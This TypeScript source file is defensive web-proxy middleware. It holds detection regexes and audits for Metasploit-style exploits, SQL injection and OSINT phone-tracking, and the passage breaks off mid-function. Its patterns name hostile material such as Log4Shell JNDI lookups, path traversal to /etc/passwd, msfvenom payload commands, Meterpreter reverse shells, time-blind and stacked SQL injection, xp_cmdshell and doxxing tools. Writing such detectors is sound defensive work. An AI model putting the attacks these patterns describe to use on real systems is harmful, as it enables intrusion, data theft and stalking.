// ===== EXPLOIT GUARD: Metasploit-style exploit defence =====
// Metasploit is a framework of exploit modules, payloads (Meterpreter),
// encoders and post-exploitation modules. This layer defends your OWN site:
// it blocks framework command/payload/module patterns and known-exploit
// HTTP signatures at the proxy, and audits an exposure inventory you hand
// it. It never runs, generates or improves an exploit or payload, and never
// scans anyone. Military-grade *style* only — not a certification.
export type ExploitOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised-testing/audit endpoints
  allowResponsePaths?: string[];  // genuine security-report endpoints
};
const EXPLOIT_ATTACK_PATH = /(?:^|\/)(?:msfconsole|msfvenom|msfrpcd|msfdb|meterpreter|exploit|payload|shellcode|reverse[_-]?shell|bind[_-]?shell)[^/]*$/i;
const EXPLOIT_URI = [
  [/\$\{\s*jndi\s*:\s*(?:ldap|rmi|dns|ldaps|iiop|corba|nds|nis):/i, "Log4Shell JNDI lookup attempt"],
  [/class\.module\.classloader/i, "Spring4Shell class-loader manipulation"],
  [/%\{\s*\(?\s*#(?:context|_memberaccess|request|session)/i, "Struts OGNL expression attempt"],
  [/\/mgmt\/tm\/util\/bash/i, "F5 BIG-IP iControl command endpoint probe"],
  [/\/autodiscover\/autodiscover\.json[^ ]*(?:x-beresource|mapi\/nspi)/i, "ProxyShell-style Exchange probe"],
  [/\/vpn\/\.\.\/vpns\//i, "Citrix ADC path-traversal exploit probe"],
  [/eval-stdin\.php/i, "PHPUnit remote-code probe"],
  [/invokefunction|call_user_func_array[^ ]*think/i, "ThinkPHP remote-code probe"],
  [/\/druid\/indexer\/v1\/(?:sampler|task)/i, "Apache Druid exploit probe"],
  [/(?:\.\.\/){3,}[^ ]*(?:etc\/passwd|win\.ini|boot\.ini)/i, "deep traversal to system files"],
  [/\/(?:cgi-bin|scripts)\/[^ ]*(?:%0a|%0d|\||;|\$\()/i, "CGI command-injection probe"],
] as [RegExp, string][];
export function inspectExploitPayload(text: string):
  { score: number; reasons: string[] } {
  const body = String(text || "").slice(0, 262_144);
  const lower = body.toLowerCase();
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(lower)) { score += points; reasons.push(reason); }
  };
  hit(/\bmsfvenom\b[^\n]{0,200}(?:-p\s+\S+|-f\s+(?:exe|elf|apk|dll|raw|psh|vba|war|jsp|php|python|perl|ruby)|-e\s+\S+)/,
    95, "msfvenom payload generation command");
  hit(/\bmsfconsole\b[^\n]{0,160}(?:-x\s|use\s+(?:exploit|auxiliary|post|payload)\/|set\s+(?:rhosts|lhost|payload))/,
    95, "msfconsole exploit session command");
  hit(/\b(?:use|load)\s+(?:exploit|auxiliary|post|payload|encoder)\/[a-z0-9_\/.-]+/,
    85, "Metasploit module selection");
  hit(/\b(?:exploit|auxiliary|post)\/(?:windows|linux|unix|multi|android|osx|bsd|solaris|aix|hpux|irix|mainframe|netware|firefox|apple_ios)\/[a-z0-9_\/.-]+/,
    80, "Metasploit exploit/auxiliary/post module path");
  hit(/\bset\s+(?:rhosts|rhost|lhost|lport|payload|targeturi|srvhost|srvport)\b[^\n]{0,120}\b(?:exploit|run|check)\b/,
    85, "exploit targeting options set then run");
  hit(/\bset\s+(?:rhosts|rhost|lhost|payload)\s+\S+/,
    45, "exploit targeting option assignment");
  hit(/\b(?:windows|linux|osx|android|java|php|python|ruby|generic|cmd)\/(?:x64\/|x86\/|aarch64\/)?(?:meterpreter|shell|vncinject|dllinject)\/(?:reverse_tcp|reverse_https?|bind_tcp|reverse_ipv6_tcp|find_tag|ordinal)\b/,
    90, "Meterpreter/reverse-shell payload name");
  hit(/\bmeterpreter\s*>|\bmeterpreter session \d+ opened\b/,
    90, "live Meterpreter session pattern");
  hit(/\b(?:getsystem|hashdump|keyscan_start|keyscan_dump|run post\/|migrate\s+\d+|getuid\b[^\n]{0,60}meterpreter)/,
    80, "Meterpreter post-exploitation command");
  hit(/\bmeterpreter\b/, 25, "Meterpreter terminology");
  hit(/\bmetasploit\b/, 20, "Metasploit terminology");
  hit(/\b(?:shikata_ga_nai|encoder\/(?:x86|x64|cmd|generic)\/|-e\s+(?:x86|x64)\/[a-z0-9_]+)/,
    75, "payload encoder (AV-evasion) pattern");
  hit(/\bauxiliary\/scanner\/[a-z0-9_\/.-]+[^\n]{0,120}(?:rhosts|threads|run)/,
    80, "Metasploit auxiliary scanner run");
  hit(/(?:\\x90){16,}|(?:%u9090){8,}|(?:\\u9090){8,}/,
    70, "NOP-sled shellcode pattern");
  hit(/\b(?:shellcode|egghunter|rop chain|return-oriented programming)\b[^\n]{0,100}(?:inject|execute|payload|overflow|exploit)/,
    65, "shellcode/exploit-development pattern");
  hit(/\bcve-\d{4}-\d{4,7}\b[^\n]{0,100}(?:exploit|poc|proof.of.concept|rce|remote code)/,
    45, "CVE exploit/PoC pattern");
  for (const [pattern, reason] of EXPLOIT_URI) hit(pattern, 90, reason);
  return { score: Math.min(score, 100), reasons };
}
// Audit an exposure inventory OF YOUR OWN systems that you hand in (service
// list / scanner summary / settings text — never credentials). Flags
// internet-exposed dangerous services, end-of-life/unpatched software and
// missing exploit-defence controls, with a fix for each.
export function auditExploitExposure(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/smbv1|smb1|ntlmv1/, "critical",
    "SMBv1/NTLMv1 enabled (EternalBlue-class exploit surface)",
    "Disable SMBv1/NTLMv1 everywhere; SMB signing + SMB3 encryption");
  exposed(/(?:rdp|3389)[^.\n]{0,80}(?:internet|public|exposed|open to|0\.0\.0\.0)|(?:internet|public)[^.\n]{0,80}(?:rdp|3389)/,
    "critical", "RDP exposed to the internet (BlueKeep/brute-force surface)",
    "RDP only via VPN/RD Gateway with MFA; never port-forward 3389");
  exposed(/(?:telnet|ftp|vnc|winrm|5985|5986|snmp|upnp)[^.\n]{0,60}(?:internet|public|exposed|enabled|open)/,
    "high", "legacy management service exposed/enabled (Telnet/FTP/VNC/WinRM/SNMP/UPnP)",
    "Disable or VPN-only every management service; UPnP off on routers");
  exposed(/(?:mysql|postgres|mssql|mongodb|redis|elasticsearch|3306|5432|1433|27017|6379|9200)[^.\n]{0,60}(?:internet|public|exposed|0\.0\.0\.0)/,
    "critical", "database/cache port exposed to the internet",
    "Databases listen on localhost/private network only, never public");
  exposed(/end.of.life|eol|unsupported (?:os|version|windows|linux)|windows (?:7|8|server 2008|server 2012)|php [57]\./,
    "high", "end-of-life software (no security patches — exploit modules target it first)",
    "Upgrade or isolate EOL systems; no internet path to them");
  exposed(/unpatched|patch(?:es)? (?:overdue|missing|behind)|critical (?:cve|vulnerabilit)/,
    "high", "unpatched/critical vulnerabilities recorded",
    "Patch criticals fast (days, not months); internet-facing first");
  exposed(/default (?:password|credential|admin)|admin\/admin|changeme/,
    "critical", "default credentials present",
    "Change every default password; unique per device, stored in a vault");
  exposed(/(?:management|admin) (?:interface|console|panel)[^.\n]{0,60}(?:internet|public|exposed)/,
    "high", "management interface exposed to the internet",
    "Admin panels VPN-only or IP-allowlisted, with MFA");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/patch|update management|wsus|automatic updates/, "high",
    "no patch management mentioned",
    "Automatic patching with a short SLA for critical/internet-facing fixes");
  missing(/edr|endpoint detection|antivirus|defender for endpoint|sentinelone|crowdstrike/,
    "high", "no EDR/antivirus mentioned (Meterpreter lands where nothing watches)",
    "EDR on every endpoint/server, tamper protection on");
  missing(/vulnerabilit(?:y|ies) (?:scan|management|assessment)|attack surface|exposure management/,
    "medium", "no own-vulnerability scanning/exposure management mentioned",
    "Scan your own estate regularly; fix internet-facing findings first");
  missing(/egress|outbound (?:firewall|allowlist|filter)/, "medium",
    "no egress filtering mentioned (reverse shells connect out freely)",
    "Egress allowlist: servers call only named services");
  missing(/least privilege|application allowlist|applocker|wdac|no local admin/,
    "medium", "no least-privilege/application-allowlist control mentioned",
    "No standing local admin; application allowlisting on servers");
  missing(/immutable|offline backup|restore drill|tested backup/, "medium",
    "no immutable/tested backups mentioned (post-exploit = ransomware)",
    "Immutable/offline backups + restore drills");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const EXPLOIT_LEAK = [
  [/\bmeterpreter session \d+ opened\b/i, "Meterpreter session output"],
  [/\bmeterpreter\s*>/i, "Meterpreter console output"],
  [/\bmsf\d*\s+(?:exploit|auxiliary|post)\([^)]*\)\s*>/i, "msfconsole prompt output"],
  [/\b(?:uid=0\(root\)|nt authority\\system)\b[^\n]{0,80}(?:shell|session|meterpreter)/i,
    "privileged shell session output"],
] as [RegExp, string][];
export class ExploitGuard {
  private options: ExploitOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: ExploitOptions = {},
    alert: Alert = (m) => console.warn("[exploit]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    let decodedPath = path;
    try { decodedPath = decodeURIComponent(path); } catch { /* keep */ }
    let decodedQuery = input.query ?? "";
    try { decodedQuery = decodeURIComponent(decodedQuery); } catch { /* keep */ }
    const attack = inspectExploitPayload(
      [input.bodyText ?? "", decodedQuery].join("\n"));
    const reasons = [...attack.reasons];
    let score = attack.score;
    if (EXPLOIT_ATTACK_PATH.test(decodedPath)) {
      score = Math.max(score, 85);
      reasons.push("exploit-framework tool path requested");
    }
    for (const [pattern, reason] of EXPLOIT_URI) {
      if (pattern.test(decodedPath) || pattern.test(decodedQuery)) {
        score = Math.max(score, 90);
        if (!reasons.includes(reason)) reasons.push(reason);
      }
    }
    const ua = String(input.headers?.["user-agent"] ?? "").toLowerCase();
    if (/\b(?:metasploit|msfconsole|msfvenom|meterpreter)\b/.test(ua)) {
      score = Math.max(score, 85);
      reasons.push("exploit-framework user-agent");
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`EXPLOIT GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons = EXPLOIT_LEAK.filter(([pattern]) => pattern.test(input.bodyText))
      .map(([, reason]) => reason + " in response");
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`EXPLOIT GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== SQL GUARD: SQLMap-style SQL injection defence =====
// SQLMap automates SQL injection: it probes parameters, fingerprints the
// database, then extracts data (union / boolean-blind / time-blind /
// error-based / stacked queries) and can reach files or OS commands on a
// vulnerable app. This layer defends your OWN site at the proxy: tool
// commands/user-agents and injection payload families are blocked in path,
// query, headers and body (after decoding/normalising obfuscation), database
// error/dump leakage is blocked in responses, and an audit checks your own
// database-hardening settings. It never injects, scans or extracts anything.
// Honest limit: the real fix is parameterised queries in the app — a proxy
// pattern layer is defence in depth, not a substitute. Military-grade
// *style* only — not a certification.
export type SqlOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own authorised-testing/audit endpoints
  allowResponsePaths?: string[];  // genuine DB-report endpoints
};
// Normalise obfuscation SQLMap/tamper scripts use so patterns see through it:
// repeated URL-decoding, + as space, SQL comments as space (MySQL /*!...*/
// executable comments keep their content), char()/chr() code lists decoded,
// hex literals decoded when printable, whitespace collapsed.
export function normalizeSqlText(text: string): string {
  let out = String(text || "").slice(0, 262_144);
  for (let i = 0; i < 3; i++) {
    try { const d = decodeURIComponent(out.replace(/\+/g, " ")); if (d === out) break; out = d; }
    catch { out = out.replace(/\+/g, " "); break; }
  }
  out = out.replace(/\/\*!\d*\s?([\s\S]*?)\*\//g, " $1 ")
    .replace(/\/\*[\s\S]*?\*\//g, " ")
    .replace(/--(?=\s|$)[^\n]*/g, " -- ")
    .replace(/\b(?:char|chr)\s*\(\s*([0-9,\s]+)\)/gi, (_m, list) => {
      const chars = String(list).split(",").map((n) => Number(n.trim()))
        .filter((n) => n >= 32 && n < 127).map((n) => String.fromCharCode(n)).join("");
      return chars ? " '" + chars + "' " : " ";
    })
    .replace(/0x([0-9a-f]{8,})/gi, (m, hex) => {
      let decoded = "";
      for (let i = 0; i + 1 < hex.length; i += 2) {
        const c = parseInt(hex.slice(i, i + 2), 16);
        if (c < 32 || c >= 127) return m;
        decoded += String.fromCharCode(c);
      }
      return " '" + decoded + "' ";
    });
  return out.replace(/\s+/g, " ").toLowerCase();
}
export function inspectSqlPayload(text: string):
  { score: number; reasons: string[] } {
  const body = normalizeSqlText(text);
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  // SQLMap tool itself: command lines with extraction options.
  hit(/\bsqlmap(?:\.py)?\b[^\n]{0,240}(?:-u\s|--url|--dbs|--tables|--columns|--dump|--os-shell|--os-pwn|--file-read|--file-write|--sql-shell|--passwords|--privileges|--roles|--is-dba|--tamper|--technique|--level|--risk|--batch|-r\s|--data|--cookie|--random-agent)/,
    95, "sqlmap extraction command");
  hit(/\bsqlmap\b/, 25, "sqlmap terminology");
  // Union-based extraction.
  hit(/\bunion\s+(?:all\s+)?select\b/, 75, "UNION SELECT extraction");
  hit(/\bunion\s+(?:all\s+)?(?:select\s+)?(?:null\s*,\s*){2,}null\b/, 70,
    "UNION column-count probing");
  // Tautology / auth bypass.
  hit(/(?:'|\")\s*(?:or|and)\s+(?:'|\")?\s*[\w@.]+\s*(?:'|\")?\s*=\s*(?:'|\")?\s*[\w@.]+\s*(?:'|\")?(?:\s*(?:--|#|\/\*))?/,
    65, "quoted tautology (auth-bypass) pattern");
  hit(/\b(?:or|and)\s+(\d+)\s*=\s*\1\b/, 60, "numeric tautology (1=1) pattern");
  hit(/(?:^|[\s=(:,])'(?:\s*(?:--|#)|\s*\/\*)/, 45,
    "quote + comment truncation probe");
  // Boolean-blind extraction.
  hit(/\b(?:and|or)\s+(?:\(?\s*select\b|substring\s*\(|substr\s*\(|mid\s*\(|ascii\s*\(|ord\s*\(|length\s*\(\s*\(?\s*select|exists\s*\(\s*select)/,
    80, "boolean-blind subquery extraction");
  hit(/\bcase\s+when\s+\(?\s*select\b/, 75, "CASE-WHEN blind extraction");
  // Time-blind extraction.
  hit(/\b(?:sleep|pg_sleep|dbms_lock\.sleep)\s*\(\s*\d/, 80, "time-blind SLEEP delay");
  hit(/\bbenchmark\s*\(\s*\d+\s*,/, 80, "time-blind BENCHMARK delay");
  hit(/\bwaitfor\s+delay\b/, 80, "time-blind WAITFOR DELAY");
  hit(/\bdbms_pipe\.receive_message\s*\(/, 80, "time-blind Oracle delay");
  hit(/\bif\s*\(\s*\(?\s*select\b[^)]{0,160}(?:sleep|benchmark)\s*\(/, 85,
    "conditional time-blind extraction");
  // Error-based extraction.
  hit(/\b(?:extractvalue|updatexml)\s*\(/, 80, "error-based extraction function");
  hit(/\bexp\s*\(\s*~\s*\(\s*select\b/, 80, "error-based EXP extraction");
  hit(/\bconvert\s*\(\s*(?:int|varchar)[^)]{0,80}\(\s*select\b/, 75,
    "error-based CONVERT extraction");
  hit(/\bgtid_subset\s*\(|\bgeometrycollection\s*\(\s*\(?\s*select\b/, 75,
    "error-based extraction function");
  // Stacked queries / destructive writes.
  hit(/;\s*(?:drop\s+(?:table|database|user)|truncate\s+table|delete\s+from|insert\s+into|update\s+\w+\s+set|alter\s+(?:table|user)|create\s+(?:table|user)|grant\s+\w+\s+on|exec(?:ute)?\s+\w)/,
    80, "stacked-query write/destructive statement");
  // Schema enumeration.
  hit(/\b(?:information_schema|pg_catalog|sys\.(?:tables|columns|databases|objects)|all_tables|all_tab_columns|sqlite_master|sqlite_schema|mysql\.(?:user|db))\b/,
    65, "database schema enumeration");
  hit(/\b(?:database|schema|user|current_user|session_user|version)\s*\(\s*\)\s*(?:,|from|\)|\s*(?:--|#))/,
    40, "database fingerprint function in payload position");
  // File / OS reach.
  hit(/\binto\s+(?:out|dump)file\b|\bload_file\s*\(/, 90,
    "SQL file read/write (INTO OUTFILE / LOAD_FILE)");
  hit(/\bxp_cmdshell\b|\bsp_oacreate\b|\bopenrowset\s*\(/, 90,
    "SQL Server OS-command procedure");
  hit(/\bcopy\s+\w+\s+(?:from|to)\s+(?:program|'[^']*')/, 85,
    "PostgreSQL COPY file/program access");
  hit(/\bpg_(?:read_file|ls_dir|stat_file)\s*\(|\butl_file\./, 85,
    "database file-access function");
  hit(/\bload\s+data\s+(?:local\s+)?infile\b/, 85, "LOAD DATA INFILE file read");
  // Probing behaviour.
  hit(/\border\s+by\s+\d{1,3}\s*(?:--|#|;|$|\s+(?:union|into)\b)/, 40,
    "ORDER BY column-count probing");
  hit(/(?:'|\")\s*\)?\s*;\s*(?:--|#)/, 45, "quote/semicolon probe sequence");
  hit(/\b(?:having|group\s+by)\s+\d+\s*=\s*\d+/, 45, "GROUP BY/HAVING probing");
  return { score: Math.min(score, 100), reasons };
}
// Audit database-hardening settings OF YOUR OWN app that you hand in
// (settings summary text — never credentials or connection strings with
// passwords). Flags the gaps SQLMap walks through, with a fix for each.
export function auditSqlHardening(input: any):
  { ok: boolean; score: number;
    findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] } {
  const text = (typeof input === "string" ? input : JSON.stringify(input ?? {}))
    .toLowerCase().slice(0, 262_144);
  const findings: { severity: "critical" | "high" | "medium"; reason: string; fix: string }[] = [];
  const exposed = (pattern: RegExp, severity: "critical" | "high" | "medium",
    reason: string, fix: string) => {
    if (pattern.test(text)) findings.push({ severity, reason, fix });
  };
  exposed(/string\s+concatenation|concatenat\w*\s+(?:sql|quer)|interpolat\w*\s+(?:sql|quer)|raw\s+sql\s+with\s+(?:user|input)|f-string\s+sql|format!\s*\(\s*\"select/,
    "critical", "SQL built by string concatenation/interpolation (the injection itself)",
    "Parameterised queries / prepared statements for every value, no exceptions");
  exposed(/(?:db|database)\s+(?:user|account)[^.]{0,60}(?:root|sa\b|admin|superuser|dba|all privileges)|connect\w*\s+as\s+(?:root|sa|postgres|sys)\b/,
    "critical", "app connects to the database as root/sa/admin (injection = full takeover)",
    "Least-privilege DB account: only the tables/operations the app needs, no FILE/SUPER/GRANT");
  exposed(/(?:mysql|postgres|mssql|oracle|mariadb|3306|5432|1433|1521)[^.]{0,60}(?:internet|public|exposed|0\.0\.0\.0)/,
    "critical", "database port exposed to the internet",
    "Database on localhost/private network only; app server is the only client");
  exposed(/xp_cmdshell\s+(?:enabled|on)|secure_file_priv\s*=\s*(?:''|""|empty|disabled)|file\s+privilege\s+granted/,
    "high", "database file/OS features enabled (xp_cmdshell / FILE privilege)",
    "Disable xp_cmdshell; set secure_file_priv to a locked folder; revoke FILE");
  exposed(/verbose\s+(?:db|database|sql)\s+errors|stack\s+trace\w*\s+(?:shown|returned|to\s+users)|display_errors\s*=\s*on/,
    "high", "verbose database errors shown to users (error-based extraction roadmap)",
    "Generic error pages; log detail server-side only");
  exposed(/default\s+(?:db|database)\s+(?:password|credential)|db\s+password\s*=\s*(?:password|changeme|admin|root)/,
    "critical", "default/weak database password",
    "Long unique DB password in a secrets manager, rotated");
  const missing = (present: RegExp, severity: "high" | "medium",
    reason: string, fix: string) => {
    if (!present.test(text)) findings.push({ severity, reason, fix });
  };
  missing(/parameteri[sz]ed|prepared statement|bind variable|placeholder|orm with parameters/,
    "high", "no parameterised queries/prepared statements mentioned",
    "Parameterise every query; allowlist sort/order identifiers separately");
  missing(/least privilege|restricted (?:db|database) (?:user|account)|read-only (?:db|database) user|limited privileges/,
    "high", "no least-privilege database account mentioned",
    "App DB user gets only needed table rights; separate read/write users");
  missing(/tls|ssl|encrypted connection|require_secure_transport/,
    "medium", "no encrypted app-to-database connection mentioned",
    "TLS for DB connections, especially across hosts");
  missing(/backup|point.in.time|restore drill/,
    "medium", "no database backups mentioned (injection can drop data)",
    "Automated backups + restore drills, immutable copies");
  missing(/audit log|query log|slow query|db monitoring|database activity/,
    "medium", "no database audit/query logging mentioned",
    "Log DDL/privilege changes and alert on schema enumeration");
  missing(/patch|update|supported version/,
    "medium", "no database patching/version support mentioned",
    "Supported DB version, patched; remove unused DB features/users");
  const score = Math.min(100, findings.reduce((sum, f) =>
    sum + (f.severity === "critical" ? 30 : f.severity === "high" ? 18 : 8), 0));
  return { ok: !findings.some((f) => f.severity !== "medium"), score, findings };
}
const SQL_LEAK = [
  [/you have an error in your sql syntax|mysql_fetch|mysqli?_query\(\)|warning:\s*mysql/i,
    "MySQL error leakage"],
  [/pg_query\(\)|psql:\s*error|postgresql.*error:\s*syntax|syntax error at or near/i,
    "PostgreSQL error leakage"],
  [/ora-\d{5}|oracle.*error/i, "Oracle error leakage"],
  [/microsoft ole db|odbc sql server|unclosed quotation mark|incorrect syntax near/i,
    "SQL Server error leakage"],
  [/sqlite3?::|sqlite error|near "[^"]*": syntax error/i, "SQLite error leakage"],
  [/sqlstate\[[0-9a-z]{5}\]/i, "SQLSTATE error leakage"],
  [/information_schema\.(?:tables|columns|schemata)/i, "schema dump in response"],
  [/\btable_name\b[^\n]{0,120}\bcolumn_name\b/i, "schema column dump in response"],
] as [RegExp, string][];
export class SqlGuard {
  private options: SqlOptions;
  private alert: Alert;
  private counts = { allowed: 0, denied: 0, responseBlocked: 0 };
  constructor(options: SqlOptions = {},
    alert: Alert = (m) => console.warn("[sql]", m)) {
    this.options = options; this.alert = alert;
  }
  stats() { return { ...this.counts }; }
  private allowedPath(path: string, prefixes?: string[]): boolean {
    return (prefixes ?? []).some((prefix) =>
      path.startsWith(normalizePath(prefix)));
  }
  decide(input: { ip?: string; path?: string; query?: string;
      bodyText?: string; headers?: Record<string, any> }):
    { allow: boolean; status?: number; score: number; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowPaths)) {
      this.counts.allowed++;
      return { allow: true, score: 0, reasons: [] };
    }
    const attack = inspectSqlPayload(
      [input.query ?? "", input.bodyText ?? ""].join("\n"));
    const reasons = [...attack.reasons];
    let score = attack.score;
    const ua = String(input.headers?.["user-agent"] ?? "").toLowerCase();
    if (/\bsqlmap\b/.test(ua)) {
      score = Math.max(score, 90);
      reasons.push("sqlmap user-agent");
    }
    const blockScore = this.options.blockScore ?? 55;
    if (score < blockScore) {
      this.counts.allowed++;
      return { allow: true, score, reasons };
    }
    this.counts.denied++;
    this.alert(`SQL GUARD blocked ${path} from ${input.ip ?? "?"} ` +
      `(score ${score}): ${reasons.join("; ")}`);
    return { allow: this.options.mode === "monitor", status: 403, score, reasons };
  }
  decideResponse(input: { path?: string; bodyText: string }):
    { block: boolean; reasons: string[] } {
    const path = normalizePath(input.path ?? "/");
    if (this.allowedPath(path, this.options.allowResponsePaths)) {
      return { block: false, reasons: [] };
    }
    const reasons = SQL_LEAK.filter(([pattern]) => pattern.test(input.bodyText))
      .map(([, reason]) => reason + " in response");
    if (!reasons.length) return { block: false, reasons };
    this.counts.responseBlocked++;
    const hash = createHash("sha256").update(input.bodyText).digest("hex").slice(0, 12);
    this.alert(`SQL GUARD response ${this.options.mode === "monitor" ? "(monitor) would block" : "blocked"} ` +
      `${path}: ${reasons.join("; ")} (body sha256:${hash})`);
    return { block: this.options.mode !== "monitor", reasons };
  }
}


// ===== OSINT PRIVACY GUARD: phone-tracking / people-search defence =====
// OSINT phone tracking starts with one phone number: tools such as
// PhoneInfoga, Holehe, Sherlock/Maigret and reverse-lookup / caller-ID
// services turn a number into carrier, rough location, linked accounts,
// name, social profiles and breach history — the raw material for SIM-swap,
// stalking and targeted scams. This layer defends your OWN site and users:
// OSINT tool commands/user-agents and people-search scraping are blocked in
// path, query, headers and body; phone-number enumeration (many distinct
// numbers probed from one source — the account-existence oracle) is capped;
// responses leaking bulk phone numbers, phone + precise location, or
// IMSI/IMEI/SIM identifiers are blocked; and an audit checks your own
// phone-privacy settings. It never looks up, tracks or profiles anyone —
// numbers seen are hashed, never logged. Honest limit: a proxy cannot
// remove data already held by carriers, data brokers or other sites; the
// audit lists the account/carrier/broker steps that shrink that footprint.
// Military-grade *style* only — not a certification.
export type OsintPrivacyOptions = {
  mode?: "enforce" | "monitor";
  blockScore?: number;
  allowPaths?: string[];          // own consented lookup/support endpoints
  allowResponsePaths?: string[];  // genuine consented directory exports
  maxDistinctNumbersPerHour?: number; // enumeration cap per source IP
  maxPhonesPerResponse?: number;  // bulk-leak threshold for responses
};
// Phone-like numbers in text (international or AU-style), digits only.
// Deliberately conservative: needs a leading +/0 and 8-15 digits total.
export function extractPhoneHashes(text: string): string[] {
  const found = new Set<string>();
  const raw = String(text || "").slice(0, 262_144);
  for (const match of raw.matchAll(/(?:\+|00)?\d[\d\s().-]{6,18}\d/g)) {
    const digits = match[0].replace(/\D/g, "");
    if (digits.length < 8 || digits.length > 15) continue;
    if (!match[0].startsWith("+") && !digits.startsWith("0") &&
        !digits.startsWith("61")) continue;
    found.add(createHash("sha256").update(digits).digest("hex").slice(0, 12));
  }
  return [...found];
}
export function inspectOsintPayload(text: string):
  { score: number; reasons: string[] } {
  let body = String(text || "").slice(0, 262_144).toLowerCase();
  for (let i = 0; i < 2; i++) {
    try { const d = decodeURIComponent(body.replace(/\+/g, " ")); if (d === body) break; body = d; }
    catch { body = body.replace(/\+/g, " "); break; }
  }
  const reasons: string[] = [];
  let score = 0;
  const hit = (pattern: RegExp, points: number, reason: string) => {
    if (pattern.test(body)) { score += points; reasons.push(reason); }
  };
  // OSINT tooling aimed at a person/number.
  hit(/\b(?:phoneinfoga|holehe|sherlock|maigret|whatsmyname|spiderfoot|maltego|recon-ng|theharvester|osintframework|blackbird|userrecon|nexfil|socialscan|ignorant|mosint|ghunt|seeker|trape)\b[^.\n]{0,160}(?:--?[a-z]|\b(?:scan|search|lookup|track|trace|find|check|username|phone|number|email)\b)/,
    90, "OSINT people-search tool command");
  hit(/\b(?:phoneinfoga|holehe|maigret|spiderfoot|maltego|recon-ng|theharvester)\b/,
    45, "OSINT tool terminology");
  // Phone-tracking / reverse-lookup abuse.
  hit(/\b(?:track|trace|locate|find|ping)\b[^.\n]{0,60}\b(?:phone|mobile|cell|number|sim|imei|imsi)\b[^.\n]{0,60}\b(?:location|gps|live|real[- ]?time|where|address|owner|name)\b/,
    85, "phone-tracking request");
  hit(/\b(?:reverse\s+phone|phone\s+(?:number\s+)?(?:lookup|search|tracker|tracking|tracer)|caller\s?id\s+(?:lookup|search|reveal)|who\s+(?:owns|called\s+from)\s+(?:this|that)?\s*(?:number|phone)|hlr\s+lookup|carrier\s+lookup\s+for)\b/,
    70, "reverse phone / caller-ID lookup");
  hit(/\b(?:truecaller|sync\.me|getcontact|eyecon|whoscall|callapp|numverify|abstractapi|veriphone)\b[^.\n]{0,120}\b(?:scrape|bulk|api|lookup|search|dump|export|bypass)\b/,
    80, "caller-ID service scraping/bulk lookup");
  // Account-existence oracle probing via phone/email.
  hit(/\b(?:check|verify|lookup|search)\b[^.\n]{0,50}\b(?:phone|mobile|number|email)\b[^.\n]{0,50}\b(?:registered|exists|account|signed\s+up|on\s+(?:whatsapp|telegram|signal|instagram|facebook|snapchat|tiktok))\b/,
    75, "account-existence oracle probe");
  hit(/\b(?:is|check\s+if)\b[^.\n]{0,40}\b(?:this\s+)?(?:number|phone|email)\b[^.\n]{0,40}\b(?:on|registered|linked|associated)\b/,
    60, "linked-account probe");
  // SIM / device identifier harvesting.
  hit(/\b(?:imsi|imei|iccid|sim\s+serial|msisdn)\b[^.\n]{0,80}\b(?:lookup|track|trace|find|get|dump|leak|database|search)\b/,
    85, "IMSI/IMEI/SIM identifier harvesting");
  hit(/\b(?:cell\s?tower|cellid|lac|mcc|mnc)\b[^.\n]{0,80}\b(?:track|locate|triangulat\w*|ping|follow)\b/,
    80, "cell-tower location tracking");
  // Data-broker / people-search scraping and doxxing.
  hit(/\b(?:scrape|harvest|dump|bulk\s+(?:download|export|search))\b[^.\n]{0,80}\b(?:phone|mobile|contact|people|personal\s+data|addresses?|profiles?)\b/,
    80, "bulk personal-data scraping");
  hit(/\b(?:dox|doxx|doxing|doxxing)\b[^.\n]{0,80}\b(?:phone|address|number|location|find|get|reveal)\b/,
    85, "doxxing request");
